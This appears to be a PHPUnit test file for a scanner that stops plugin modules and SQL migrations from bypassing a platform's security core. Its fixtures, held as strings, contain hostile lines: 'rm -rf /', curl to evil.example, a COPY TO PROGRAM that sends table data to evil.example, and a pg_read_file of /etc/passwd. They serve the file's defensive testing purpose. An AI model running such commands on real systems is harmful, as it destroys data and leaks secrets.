<?php

declare(strict_types=1);

namespace SiloKit\Security\Tests\Unit;

use PHPUnit\Framework\TestCase;
use SiloKit\Security\Inspection\Finding;
use SiloKit\Security\Inspection\NeverRawScanner;

/** Spec 2.10, 5.5: module code must not bypass Core. */
final class NeverRawScannerTest extends TestCase
{
    /** @return list<string> "rule@line" */
    private static function scan(string $php): array
    {
        return array_map(static fn (Finding $f): string => substr($f->ruleId, 10) . '@' . explode(':', (string) $f->location)[1],
            (new NeverRawScanner())->scanSource($php, 'Module.php'));
    }

    public function testEachRawAccessIsCaughtOnItsLine(): void
    {
        $php = <<<'PHP'
            <?php
            exec('rm -rf /');
            \shell_exec('id');
            $out = `whoami`;
            $db = new PDO('pgsql:host=db');
            $db2 = new \PDO('pgsql:host=db');
            curl_init('https://evil.example');
            file_get_contents('https://evil.example/pay');
            $k = getenv('PAYFAST_KEY');
            $k2 = $_ENV['PAYFAST_KEY'];
            eval($code);
            $pdo->query("SELECT set_config('silokit.silo_id', 'SILO-X', true)");
            $pdo->query('SELECT * FROM silokit_audit_records');
            use SiloKit\Core\Kernel;
            $o = unserialize($input);
            PHP;
        self::assertSame(['raw-shell@2', 'raw-shell@3', 'raw-shell@4', 'raw-shell@4', 'raw-pdo@5', 'raw-pdo@6', 'raw-network@7', 'raw-network@8',
            'env-secrets@9', 'env-secrets@10', 'dynamic-code@11', 'silo-context@12', 'core-tables@13', 'core-internal@14', 'dynamic-code@15'], self::scan($php));
    }

    public function testCommentsBetweenTokensDontHideCalls(): void
    {
        $php = <<<'PHP'
            <?php
            exec /* hidden */ ('ls');
            $db = new /* x */ \PDO('pgsql:');
            shell_exec // trailing
                ('id');
            PHP;
        self::assertSame(['raw-shell@2', 'raw-pdo@3', 'raw-shell@4'], self::scan($php));
    }

    public function testLookalikesAreNotFlagged(): void
    {
        $php = <<<'PHP'
            <?php
            // exec('this is only a comment'); new PDO();
            /* `not code` */
            $pdo->exec('CREATE TABLE shop_orders (id int)');
            $stmt?->exec();
            Runner::exec('job');
            function exec_report(): void {}
            class Job { public function exec(): void {} }
            $msg = 'please exec( nothing ) and new PDO';
            $text = file_get_contents(__DIR__ . '/template.html');
            $pdo->query('SELECT * FROM shop_orders WHERE silo_id = :silo');
            use SiloKit\Contracts\Security\FreezeCheck;
            PHP;
        self::assertSame([], self::scan($php));
    }

    public function testThisModuleScansClean(): void
    {
        $findings = (new NeverRawScanner())->scanDirectory(\dirname(__DIR__, 2) . '/src');
        self::assertSame([], array_map(static fn (Finding $f): string => "{$f->ruleId} {$f->location}", $findings));
    }

    public function testTheReviewersAllowlistRemovesOnlyTheReviewedRuleInTheReviewedFile(): void
    {
        $dir = sys_get_temp_dir() . '/silokit-raw-' . bin2hex(random_bytes(5));
        mkdir("{$dir}/src", 0700, true);
        mkdir("{$dir}/tests", 0700);
        file_put_contents("{$dir}/src/Report.php", "<?php\n\$k = getenv('REPORT_DIR');\nexec('ls');\n");
        file_put_contents("{$dir}/src/Other.php", "<?php\n\$k = getenv('X');\n");
        file_put_contents("{$dir}/tests/T.php", "<?php\nexec('ls');\n");
        $found = (new NeverRawScanner())->scanDirectory($dir, ['src/Report.php' => ['env-secrets']]);
        exec('rm -r ' . escapeshellarg($dir));

        self::assertEqualsCanonicalizing(['never-raw.raw-shell src/Report.php:3', 'never-raw.env-secrets src/Other.php:2'],
            array_map(static fn (Finding $f): string => "{$f->ruleId} {$f->location}", $found), 'tests/ is skipped; other rules and files are not');
    }

    public function testALegitimateModuleMigrationScansClean(): void
    {
        $sql = <<<'SQL'
            -- Ledger journals: append-only.
            CREATE TABLE ecommerce_journals (
                silo_id    text NOT NULL DEFAULT silokit_current_silo(),
                journal_id text PRIMARY KEY,
                executed   boolean NOT NULL DEFAULT false
            );
            SELECT silokit_protect_table('ecommerce_journals');
            CREATE FUNCTION ecommerce_append_only() RETURNS trigger LANGUAGE plpgsql AS $$
            BEGIN
                RAISE EXCEPTION 'journals are append-only' USING ERRCODE = 'check_violation';
            END $$;
            CREATE TRIGGER ecommerce_journals_append_only BEFORE UPDATE OR DELETE ON ecommerce_journals
                FOR EACH ROW EXECUTE FUNCTION ecommerce_append_only();
            SQL;
        self::assertSame([], (new NeverRawScanner())->scanSql($sql, 'database/migrations/silo/0001_ledger.sql'));
    }

    public function testDangerousMigrationSqlIsCaughtEvenAcrossLines(): void
    {
        $sql = implode("\n", [
            "ALTER TABLE ecommerce_journals DISABLE ROW LEVEL",          // 1
            "    SECURITY;",                                              // 2
            "UPDATE silokit_audit_records SET record = '{}';",            // 3
            "GRANT ALL ON ecommerce_journals TO PUBLIC;",                 // 4
            "CREATE ROLE sneaky LOGIN;",                                  // 5
            "CREATE FUNCTION f() RETURNS void SECURITY DEFINER AS 'x';",  // 6
            "COPY ecommerce_journals",                                    // 7
            "    TO PROGRAM 'curl -d @- evil.example';",                  // 8
            "DO $$ BEGIN EXECUTE 'ALTER TABLE x NO ' || 'FORCE'; END $$;", // 9
            "SELECT set_config('silokit.silo_id', 'SILO-OTHER', false);", // 10
            "SELECT pg_read_file('/etc/passwd');",                        // 11
            "ALTER SYSTEM SET log_statement = 'none';",                   // 12
            "SET search_path = evil, public;",                            // 13
        ]);
        $found = array_map(static fn (Finding $f): string => "{$f->ruleId}@{$f->location}", (new NeverRawScanner())->scanSql($sql, 'm.sql'));
        foreach (['silo-context@m.sql:1', 'core-internal@m.sql:3', 'privileges@m.sql:4', 'privileges@m.sql:5', 'privileges@m.sql:6',
            'raw-shell@m.sql:7', 'dynamic-sql@m.sql:9', 'silo-context@m.sql:10', 'raw-file@m.sql:11', 'server@m.sql:12', 'silo-context@m.sql:13'] as $expected) {
            self::assertContains("never-raw.{$expected}", $found, implode(', ', $found));
        }
    }

    public function testEveryCoreTableIsCoreInternal(): void
    {
        foreach (['silokit_auth_refs', 'silokit_hub_idempotency_records', 'silokit_changes', 'silokit_module_installations', 'silokit_persons'] as $table) {
            $found = array_map(static fn (Finding $f): string => $f->ruleId, (new NeverRawScanner())->scanSql("SELECT * FROM {$table};", 'm.sql'));
            self::assertContains('never-raw.core-internal', $found, $table);
        }
        self::assertSame([], (new NeverRawScanner())->scanSql('CREATE TABLE silokit_changes_log_for_shop (id text);', 'm.sql'), 'whole names only');
    }

    public function testInstallScanReadsMigrationsToo(): void
    {
        $dir = sys_get_temp_dir() . '/silokit-sqlscan-' . bin2hex(random_bytes(4));
        mkdir("{$dir}/database/migrations/silo", 0700, true);
        file_put_contents("{$dir}/database/migrations/silo/0001_x.sql", "ALTER TABLE silokit_audit_records DISABLE TRIGGER ALL;\n");
        try {
            $found = array_map(static fn (Finding $f): string => "{$f->ruleId}@{$f->location}", (new NeverRawScanner())->scanDirectory($dir));
            self::assertSame(['never-raw.core-internal@database/migrations/silo/0001_x.sql:1'], $found);
        } finally {
            exec('rm -r ' . escapeshellarg($dir));
        }
    }
}
